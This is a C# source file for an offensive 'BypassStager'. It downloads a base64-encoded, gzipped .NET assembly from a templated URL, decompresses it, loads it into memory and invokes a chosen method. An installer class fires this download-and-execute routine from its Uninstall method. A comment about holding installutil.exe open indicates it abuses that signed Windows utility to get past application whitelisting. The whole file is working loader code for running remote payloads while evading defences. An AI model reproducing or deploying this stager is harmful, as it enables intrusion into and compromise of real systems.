using System;
using System.Management.Automation;
using System.Management.Automation.Runspaces;
using System.Collections.ObjectModel;
using System.Net;
using System.Reflection;    
using System.Threading;


namespace BypassStager
{
    public class Program
    {

        public static string defaultDownloadUrl = "{downloadUrl}";
        public static string defaultPayloadClass  = "{payload_class}";
        public static string defaultPayloadMethod = "{payload_method}";
        public static string defaultArguments = "{payload_arguments}";
        public static void FetchAndExecute(string url, string arguments)
        {
            try
            {

                if (string.IsNullOrEmpty(url))
                {
                    url = defaultDownloadUrl;
                }
                if (string.IsNullOrEmpty(arguments)) 
                {
                    arguments = defaultArguments;
                }
                Console.WriteLine("Fetching and executing payload from URL: " + url);
                Console.WriteLine("Using arguments: " + arguments);
                using (WebClient wc = new WebClient())
                {
                    // Your automated bash script handles this URL/payload generation
                    string base64StringGzipPayload = wc.DownloadString(url);
                    if (string.IsNullOrEmpty(base64StringGzipPayload))
                    {
                        throw new Exception("Downloaded payload is empty.");
                    }
                    byte [] compressedBytes = Convert.FromBase64String(base64StringGzipPayload); 
                    byte [] assemblyBytes;
                    using (var ms = new System.IO.MemoryStream(compressedBytes))
                    using (var gzip = new System.IO.Compression.GZipStream(ms, System.IO.Compression.CompressionMode.Decompress))
                    using (var outMs = new System.IO.MemoryStream())
                    {
                        gzip.CopyTo(outMs);
                        assemblyBytes = outMs.ToArray();
                    }
                    Assembly assembly = Assembly.Load(assemblyBytes);
                    Type type = assembly.GetType(defaultPayloadClass);
                    MethodInfo method = null;
                    if (type != null)
                    {
                        Console.WriteLine("Attempting to get method: " + defaultPayloadMethod + " from type: " + type.FullName);
                        method = type.GetMethod(defaultPayloadMethod);
                    }
                    if (method == null)
                    {
                        Console.WriteLine("Method not found: " + defaultPayloadMethod);
                        foreach (Type t in assembly.GetTypes())
                        {
                            foreach (MethodInfo m in t.GetMethods(BindingFlags.Public | BindingFlags.Static | BindingFlags.NonPublic ))
                            {
                                if (m.Name == defaultPayloadMethod || m.Name == "Main")
                                {
                                    type = t;
                                    method = m;
                                    break;                                
                                }
                                else
                                {
                                    Console.WriteLine("Method " + m.Name + " in type " + t.FullName + " does not match expected method name.");
                                        
                                }
                            }
                        }
                    }
                    object[] methodArgs = null;
                    if (method != null)
                    {
                        ParameterInfo[] parameters = method.GetParameters();
                        if (parameters.Length > 0 && parameters[0].ParameterType == typeof(string[]) )
                        {
                            string [] args = null;
                            if (arguments == null || arguments == "") {
                                Console.WriteLine("No arguments provided.");
                                args = new string[0];
                            }
                            else 
                            {
                                Console.WriteLine("Arguments provided: " + arguments);
                                args = arguments.Split(' ');
                            }
                            methodArgs = new object[] { args };
                            Console.WriteLine("Method arguments set: " + string.Join(" ", args));
                        }
                        else
                        {
                            methodArgs = null;
                            Console.WriteLine("Method has no parameters or parameters do not match expected type.");
                        }
                        // Execution blocks here, holding installutil.exe open
                        method.Invoke(null, methodArgs);
                    }

                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("An error occurred during execution: " + ex.Message);
            }
        }
        public static void Main(string[] args)
        {
            if (args.Length > 0)
            {
                string downloadUrl = args[0];
                string arguments = args.Length > 1 ? args[1] : null;
                FetchAndExecute(downloadUrl, arguments);
            }
            else
            {
                FetchAndExecute(null, null);
            }
        }        
    }


    public class ThreadRunner
    {
        public static void Run(string downloadUrl, string arguments)
        {


            Thread thread = new Thread(() => Program.FetchAndExecute(downloadUrl, arguments));
            thread.IsBackground = false;
            thread.Start();

        }
    }

    [System.ComponentModel.RunInstaller(true)]
    public class Sample : System.Configuration.Install.Installer
    {
        string downloadUrl = null;
        string arguments = null;
        public void initalize()
        {
            if (Context.Parameters.ContainsKey("downloadUrl"))
            {
                downloadUrl = Context.Parameters["downloadUrl"];
            }
            if (Context.Parameters.ContainsKey("arguments"))
            {
                arguments = Context.Parameters["arguments"];
            }
        }
        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            initalize();    
            ThreadRunner.Run(this.downloadUrl, this.arguments);
        }

        private void LaunchThread()
        {
            initalize();    
            ThreadRunner.Run(this.downloadUrl, this.arguments);
        }
    }
}
